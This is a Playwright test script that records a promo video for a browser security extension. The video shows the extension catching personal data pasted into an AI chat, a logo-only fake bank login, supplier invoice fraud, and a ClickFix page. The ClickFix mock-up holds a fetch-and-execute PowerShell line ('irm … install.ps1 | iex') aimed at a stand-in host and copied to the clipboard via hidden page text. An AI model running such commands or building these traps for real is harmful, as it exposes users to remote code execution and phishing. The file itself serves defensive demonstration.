// A short customer-facing video from the real built extension in personal mode, on neutral local
// demo pages. Opt-in, not part of the e2e run:
//   SBG_DEMO=1 SBG_LANG=tr SBG_VIDEO_DIR=<dir> pnpm --filter @sbg/extension exec playwright test promo-video-090
// Frames (JPEG) and an ffmpeg concat list land in SBG_VIDEO_DIR (see demo-video.spec.ts).
// No bank is named: the warning card's brand name is covered in the recording (SBG_MASK=0 shows it).
import type { Page } from '@playwright/test';
import { TR_LOGOS } from '../../src/content/tr-logo-data.js';
import { caption, recorder } from './fixtures/demo-recorder.js';
import { cardShown, expect, pasteText, test } from './harness.js';

const lang = process.env['SBG_LANG'] === 'en' ? 'en' : 'tr';
const T =
  lang === 'tr'
    ? {
        hook1: 'Çalışanlarınız tarayıcıda.',
        hook2: 'Saldırılar da.',
        c1: 'Yapay zekaya giden kişisel veri',
        c1s: 'T.C. kimlik no, IBAN, kart: gönderilmeden önce cihazda yakalanır',
        ai: 'Bir çalışan müşteri bilgisini yapay zeka aracına yapıştırıyor…',
        aiDone: 'Gönderilmeden durduruldu. Metin cihazdan çıkmadı.',
        c2: 'Sahte banka sayfaları',
        c2s: 'Türk bankalarına özel: logolar cihazda tanınır',
        bank: 'Adres bankanın değil. Sayfada banka adı yazmıyor, yalnızca logosu var…',
        bankDone: 'Logo tanındı, adres bankaya ait değil: uyarı.',
        mask: 'banka adı',
        aiTitle: 'Yapay zeka asistanı',
        aiHint: 'Bir şey sorun…',
        aiSend: 'Gönder',
        clip: 'Panodan yapıştırılan',
        c3: 'Sahte fatura e-postaları',
        c3s: 'Tanıdık tedarikçi, başka uzantı, yeni IBAN',
        mail: 'Tedarikçinizin adıyla, ama .co uzantısından gelen bir IBAN…',
        mailDone: 'Ödemeden önce telefonla teyit edin.',
        c4: 'ClickFix tuzakları',
        c4s: '"Robot olmadığınızı doğrulayın" diyen sayfalar',
        hidden: 'Sayfa, panoya gizlice bir komut yazmaya çalışıyor…',
        hiddenDone: 'Komut panoya yazılamadı.',
        org: 'Kurumlar için',
        list: [
          'Yönetim konsolu: politika, raporlar, cihaz durumu',
          'KVKK kanıt paketi ve değiştirilemez denetim kaydı',
          'Çalışan, kurumuna ne gönderildiğini kendisi görür',
          'USOM zararlı alan adı listesi (isteğe bağlı)',
          'Kendi sunucunuzda; kullanıcı sınırı yok',
        ],
        end1: 'Veri cihazdan çıkmaz',
        end2: 'Açık kaynak · Chrome ve Edge',
        cta: 'Pilot için yazın',
        bankTitle: 'İnternet Şubesi',
        bankNo: 'Müşteri numarası',
        pass: 'Parola',
        bankGo: 'Giriş',
        check: 'Tarayıcınız denetleniyor',
        checkP: 'Devam etmek için düğmeye basın.',
        cont: 'Devam et',
        copied: 'Panoya kopyalandı ✓',
        inbox: 'Gelen kutusu',
        vendor: 'Tedarikçi A.Ş.',
        subject: 'Aralık faturası',
        body: 'Merhaba, Aralık faturası ektedir. Ödemeyi şu hesaba yapabilirsiniz:',
        paste: 'Müşteri: Ayşe Yılmaz, TC 20433218148', // generated vector, docs/DETECTORS.md
      }
    : {
        hook1: 'Your people work in the browser.',
        hook2: 'So do the attacks.',
        c1: 'Personal data going to AI tools',
        c1s: 'National ID, IBAN, card numbers: caught on the device before they are sent',
        ai: 'An employee pastes customer data into an AI tool…',
        aiDone: 'Stopped before it was sent. The text never left the device.',
        c2: 'Fake bank pages',
        c2s: 'Built for Turkish banks: logos are recognised on the device',
        bank: 'Not the bank’s address. The bank is not named; only its logo is shown…',
        bankDone: 'Logo recognised, address not the bank’s: warning.',
        mask: 'bank name',
        aiTitle: 'AI assistant',
        aiHint: 'Ask anything…',
        aiSend: 'Send',
        clip: 'Pasted from the clipboard',
        c3: 'Invoice fraud by email',
        c3s: 'A known supplier, another ending, a new IBAN',
        mail: 'An IBAN under your supplier’s name, but from a .co address…',
        mailDone: 'Confirm by phone before you pay.',
        c4: 'ClickFix traps',
        c4s: 'Pages that say "verify you are human"',
        hidden: 'The page tries to slip a command into the clipboard…',
        hiddenDone: 'The command could not reach the clipboard.',
        org: 'For organisations',
        list: [
          'Console: policy, reports, device status',
          'KVKK evidence pack and tamper-evident audit log',
          'Employees can see what was sent to their organisation',
          'National (USOM) malicious-domain list (optional)',
          'Self-hosted; no user limit',
        ],
        end1: 'Data stays on the device',
        end2: 'Open source · Chrome and Edge',
        cta: 'Get in touch for a pilot',
        bankTitle: 'İnternet Şubesi',
        bankNo: 'Müşteri numarası',
        pass: 'Parola',
        bankGo: 'Giriş',
        check: 'Checking your browser',
        checkP: 'Press the button to continue.',
        cont: 'Continue',
        copied: 'Copied to the clipboard ✓',
        inbox: 'Inbox',
        vendor: 'Supplier Ltd.',
        subject: 'December invoice',
        body: 'Hello, the December invoice is attached. You can pay into this account:',
        paste: 'Customer: Ayşe Yılmaz, TC 20433218148', // generated vector, docs/DETECTORS.md
      };
const TITLE = 'Scanfend Browser Guard';
const REPO = 'github.com/korkmazgozC/scanfend-browserguard';
const CHAIN = 'irm https://get.sbg-test.invalid/install.ps1 | iex';
const IBAN = 'TR82 0082 1010 3413 1647 5255 34'; // generated vector, docs/DETECTORS.md
const BANK_HOST = 'musteri-islem.sbg-test.com';
// Where the brand name sits on the warning card at 1280×720 (measured from a recording).
const MASK = lang === 'tr' ? { left: 495, top: 324, width: 89, height: 22 } : { left: 577, top: 324, width: 89, height: 22 };

const css =
  'body{margin:0;background:#f3f4f6;color:#111;font:16px "Segoe UI",system-ui,sans-serif}' +
  '.box{width:440px;margin:130px auto;background:#fff;border:1px solid #e3e6eb;border-radius:12px;padding:32px;box-shadow:0 6px 24px rgba(0,0,0,.06)}' +
  'h1{font-size:22px;margin:14px 0 18px}input{display:block;width:100%;box-sizing:border-box;margin:10px 0;padding:11px;border:1px solid #c9ced6;border-radius:8px;font:inherit}' +
  'button{margin-top:12px;padding:11px 22px;border:1px solid #111;border-radius:8px;background:#111;color:#fff;font:inherit}' +
  'pre{background:#111;color:#eee;padding:14px;border-radius:8px;font:15px Consolas,monospace;white-space:pre-wrap}#ok{margin-left:14px;color:#333}';
const doc = (title: string, body: string) =>
  `<!doctype html><html lang="${lang}"><head><meta charset="utf-8"><title>${title}</title><style>${css}</style></head><body>${body}</body></html>`;
// A blurred grey mosaic of the shipped brightness grid stands in for a bank logo (no brand artwork here).
const bankLogo = () => {
  const logo = TR_LOGOS.find((l) => l.brand === 'garanti');
  if (!logo) throw new Error('no logo grid');
  const cells = Array.from(logo.signature, (c, i) => {
    const v = parseInt(c, 16) * 17;
    return `<rect x="${i % 16}" y="${Math.floor(i / 16)}" width="1" height="1" fill="rgb(${v},${v},${v})"/>`;
  }).join('');
  return `<svg xmlns="http://www.w3.org/2000/svg" width="${Math.round(64 * logo.ratio)}" height="64" viewBox="0 0 16 16" preserveAspectRatio="none" shape-rendering="crispEdges">${cells}</svg>`;
};
// Texts reach the page as data attributes; the scripts below are constant.
const attr = (v: string) => v.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
const copyButton = (label: string) => `<button id="copy" data-cmd="${attr(CHAIN)}" data-ok="${attr(T.copied)}">${label}</button><span id="ok"></span>`;
const copyScript =
  "<script>const b=document.getElementById('copy');b.addEventListener('click',()=>navigator.clipboard.writeText(b.dataset.cmd).then(()=>{document.getElementById('ok').textContent=b.dataset.ok}).catch(()=>{}));</script>";

const mailPage = () =>
  doc(
    'Web mail',
    `<div style="max-width:820px;margin:70px auto;background:#fff;border:1px solid #e3e6eb;border-radius:12px;padding:28px"><div role="main" id="main" data-iban="${attr(IBAN)}" data-v="${attr(T.vendor)}" data-s="${attr(T.subject)}" data-b="${attr(T.body)}" data-i="${attr(T.inbox)}"></div></div>
<script>
  const main=document.getElementById('main');
  const IBAN=main.dataset.iban, V=main.dataset.v, S=main.dataset.s, B=main.dataset.b, I=main.dataset.i;
  const el=(tag,text,attrs={})=>{const e=document.createElement(tag);if(text)e.textContent=text;for(const[k,v]of Object.entries(attrs))e.setAttribute(k,v);return e;};
  const render=()=>{main.replaceChildren();
    if((location.hash.slice(1)||'inbox')==='inbox'){main.append(el('h2',I));const grid=el('table','',{role:'grid',style:'width:100%;line-height:2.4'});main.append(grid);
      for(const m of ['muhasebe@tedarikci.com.tr','satis@tedarikci.com.tr']){const row=el('tr','',{role:'row'});const cell=el('td','',{role:'gridcell'});
        cell.append(el('span',V,{email:m,style:'font-weight:600'}),el('span','  '+S));row.append(cell);grid.append(row);}return;}
    const h3=el('h3');h3.append(el('span',V,{email:'muhasebe@tedarikci.co'}),el('span','  <muhasebe@tedarikci.co>',{style:'font-weight:400;color:#666'}));
    main.append(h3,el('div',B+' '+IBAN,{id:'body',style:'line-height:1.7'}));};
  window.addEventListener('hashchange',render);render();
</script>`,
  );


type Block = { text: string; css: string };
/** A full-screen dark slate built from text blocks, with the product name and a progress bar. */
async function stage(page: Page, blocks: Block[], step = 0) {
  await page.goto('about:blank');
  await page.evaluate(
    ([bs, title, at]) => {
      const add = (parent: HTMLElement, text: string, style: string) => {
        const d = document.createElement('div');
        d.textContent = text;
        d.style.cssText = style;
        parent.appendChild(d);
        return d;
      };
      document.body.style.cssText =
        'margin:0;height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:14px;' +
        'background:radial-gradient(ellipse at 50% 40%,#1d1d1f 0%,#0a0a0a 70%);font-family:"Segoe UI",system-ui,sans-serif;color:#fff';
      add(document.body, title, 'position:fixed;top:30px;left:40px;font-size:17px;font-weight:600;letter-spacing:.04em;color:#9a9a9a');
      for (const b of bs) add(document.body, b.text, `text-align:center;padding:0 60px;${b.css}`);
      if (at > 0) {
        const bar = add(document.body, '', 'position:fixed;bottom:36px;left:50%;transform:translateX(-50%);display:flex;gap:10px');
        for (let i = 1; i <= 4; i++) add(bar, '', `width:64px;height:4px;border-radius:2px;background:${i <= at ? '#fff' : '#3a3a3a'}`);
      }
    },
    [blocks, TITLE, step] as const,
  );
}
const chapter = (page: Page, n: number, title: string, sub: string) =>
  stage(
    page,
    [
      { text: `0${n}`, css: 'font-size:22px;font-weight:600;color:#8a8a8a;letter-spacing:.2em' },
      { text: title, css: 'font-size:52px;font-weight:700;line-height:1.15' },
      { text: sub, css: 'font-size:23px;font-weight:400;color:#bdbdbd;margin-top:6px' },
    ],
    n,
  );
/** A strip that shows the page's address, as the browser's address bar would. */
async function addressBar(page: Page, host: string) {
  await page.evaluate((h) => {
    const bar = document.createElement('div');
    bar.style.cssText =
      'position:fixed;top:0;left:0;right:0;height:46px;background:#e4e6ea;border-bottom:1px solid #cfd2d8;display:flex;align-items:center;justify-content:center;z-index:2147483000';
    const pill = document.createElement('div');
    pill.textContent = `https://${h}`;
    pill.style.cssText = 'background:#fff;border-radius:16px;padding:6px 22px;min-width:520px;font:15px "Segoe UI",system-ui,sans-serif;color:#222';
    bar.appendChild(pill);
    document.documentElement.appendChild(bar);
  }, host);
}
/** Covers the brand name on the warning card; the video names no bank. */
async function maskBrand(page: Page) {
  if (process.env['SBG_MASK'] === '0' || MASK.width === 0) return;
  await page.evaluate(
    ([m, label]) => {
      const el = document.createElement('div');
      el.textContent = label;
      el.style.cssText =
        `position:fixed;left:${m.left}px;top:${m.top}px;width:${m.width}px;height:${m.height}px;z-index:2147483647;background:#111;color:#fff;border-radius:5px;` +
        'font:600 13px "Segoe UI",system-ui,sans-serif;display:flex;align-items:center;justify-content:center';
      document.documentElement.appendChild(el);
    },
    [MASK, T.mask] as const,
  );
}

test.skip(
  process.env['SBG_DEMO'] !== '1' || process.env['SBG_VIDEO_DIR'] === undefined,
  'demo video is opt-in (SBG_DEMO=1, SBG_VIDEO_DIR)',
);
test.use({ mode: 'personal' });
test.setTimeout(180_000);

test('promo video 0.9.0', async ({ page, context, sw }) => {
  const wait = (ms: number) => page.waitForTimeout(ms);
  const serve = (host: string, body: string) =>
    context.route(`https://${host}/**`, (r) => r.fulfill({ status: 200, contentType: 'text/html; charset=utf-8', body }));
  const bankPage = doc(
    T.bankTitle,
    `<div style="height:46px"></div><div style="background:#fff;border-bottom:1px solid #e3e6eb;padding:18px 60px"><img src="/logo.svg" alt="" style="width:230px;height:44px;filter:blur(6px)"></div>` +
      `<div class="box" style="margin-top:70px"><h1 style="margin-top:0">${T.bankTitle}</h1><form action="x.php" method="post"><input name="no" placeholder="${T.bankNo}"><input type="password" name="p" placeholder="${T.pass}"><button type="submit">${T.bankGo}</button></form></div>`,
  );
  await context.route(`https://${BANK_HOST}/**`, (r) =>
    r.request().url().endsWith('/logo.svg')
      ? r.fulfill({ status: 200, contentType: 'image/svg+xml', body: bankLogo() })
      : r.fulfill({ status: 200, contentType: 'text/html; charset=utf-8', body: bankPage }),
  );
  await serve(
    'kontrol.sbg-test.com',
    doc('Check', `<div class="box"><h1>${T.check}</h1><p>${T.checkP}</p>${copyButton(T.cont)}<pre style="opacity:0.01;height:1px;padding:0;margin:0">${CHAIN}</pre></div>${copyScript}`),
  );
  await serve('mail.google.com', mailPage());
  // A neutral chat page on the AI tool's host (the harness serves a bare test form there).
  await serve(
    'chatgpt.com',
    doc(
      T.aiTitle,
      `<div style="max-width:760px;margin:0 auto;height:100vh;display:flex;flex-direction:column;justify-content:center;gap:22px">` +
        `<h1 style="text-align:center;font-size:34px;margin:0">${T.aiTitle}</h1>` +
        `<div id="clip" hidden style="align-self:flex-end;max-width:70%;background:#111;color:#fff;border-radius:16px 16px 4px 16px;padding:12px 18px"><div style="font-size:12px;color:#aaa;margin-bottom:4px">${T.clip}</div><span id="clip-text"></span></div>` +
        `<form id="composer" style="display:flex;gap:10px;align-items:flex-end;background:#fff;border:1px solid #d5d8de;border-radius:18px;padding:12px;box-shadow:0 6px 24px rgba(0,0,0,.06)">` +
        `<textarea id="prompt-textarea" rows="2" placeholder="${T.aiHint}" style="flex:1;border:0;outline:0;resize:none;font:inherit;padding:8px"></textarea>` +
        `<button type="button" id="send" data-testid="send-button" style="margin:0;border-radius:12px">${T.aiSend}</button></form></div>`,
    ),
  );

  await page.goto('about:blank');
  const stop = recorder(page, process.env['SBG_VIDEO_DIR'] ?? '');
  await stage(page, [
    { text: T.hook1, css: 'font-size:58px;font-weight:700' },
    { text: T.hook2, css: 'font-size:58px;font-weight:700;color:#9a9a9a' },
  ]);
  await wait(2600);

  // 1. Personal data pasted into an AI tool.
  await chapter(page, 1, T.c1, T.c1s);
  await wait(2000);
  await page.goto('https://chatgpt.com/');
  await caption(page, T.ai);
  await wait(1700);
  await page.evaluate((text) => {
    const chip = document.getElementById('clip');
    const span = document.getElementById('clip-text');
    if (chip && span) {
      span.textContent = text;
      chip.hidden = false;
    }
  }, T.paste);
  await wait(1100);
  await pasteText(page, '#prompt-textarea', T.paste);
  await expect.poll(() => cardShown(page)).toBe(1);
  await wait(1300);
  await caption(page, T.aiDone);
  await wait(3200);

  // 2. A bank copy that shows the brand only as its logo.
  await chapter(page, 2, T.c2, T.c2s);
  await wait(2000);
  await page.goto(`https://${BANK_HOST}/`);
  await addressBar(page, BANK_HOST);
  await caption(page, T.bank, 'bottom');
  await expect.poll(() => cardShown(page), { timeout: 15_000 }).toBe(1);
  await maskBrand(page);
  await wait(2400);
  await caption(page, T.bankDone, 'bottom');
  await wait(3400);

  // 3. Web mail: a known supplier name under another ending, with an IBAN.
  await chapter(page, 3, T.c3, T.c3s);
  await wait(2000);
  await page.goto('https://mail.google.com/mail/u/0/#inbox');
  await expect
    .poll(() => sw.evaluate(async () => ((await chrome.storage.local.get('becKnown')).becKnown as unknown[] | undefined)?.length ?? 0), { timeout: 15_000 })
    .toBeGreaterThan(0);
  await wait(900);
  await page.evaluate(() => (location.hash = '#mail'));
  await caption(page, T.mail);
  await expect.poll(() => cardShown(page), { timeout: 15_000 }).toBe(1);
  await wait(2200);
  await caption(page, T.mailDone);
  await wait(3200);

  // 4. A command hidden on the page cannot reach the clipboard.
  await chapter(page, 4, T.c4, T.c4s);
  await wait(2000);
  await page.goto('https://kontrol.sbg-test.com/');
  await page.evaluate(() => navigator.clipboard.writeText('-'));
  await caption(page, T.hidden);
  await wait(2000);
  await page.click('#copy');
  await expect.poll(() => cardShown(page)).toBe(1);
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('-');
  await wait(1200);
  await caption(page, T.hiddenDone);
  await wait(3000);

  await stage(page, [
    { text: T.org, css: 'font-size:42px;font-weight:700;margin-bottom:10px' },
    ...T.list.map((text) => ({ text, css: 'font-size:25px;font-weight:400;color:#d0d0d0;border-top:1px solid #2c2c2c;padding:12px 30px;width:760px' })),
  ]);
  await wait(5500);

  await stage(page, [
    { text: T.end1, css: 'font-size:56px;font-weight:700' },
    { text: T.end2, css: 'font-size:25px;font-weight:400;color:#bdbdbd' },
    { text: T.cta, css: 'font-size:22px;font-weight:600;color:#111;background:#fff;border-radius:26px;padding:12px 34px;margin-top:22px' },
    { text: REPO, css: 'font-size:19px;font-weight:400;color:#8a8a8a;margin-top:10px' },
  ]);
  await wait(4000);
  await stop();
});
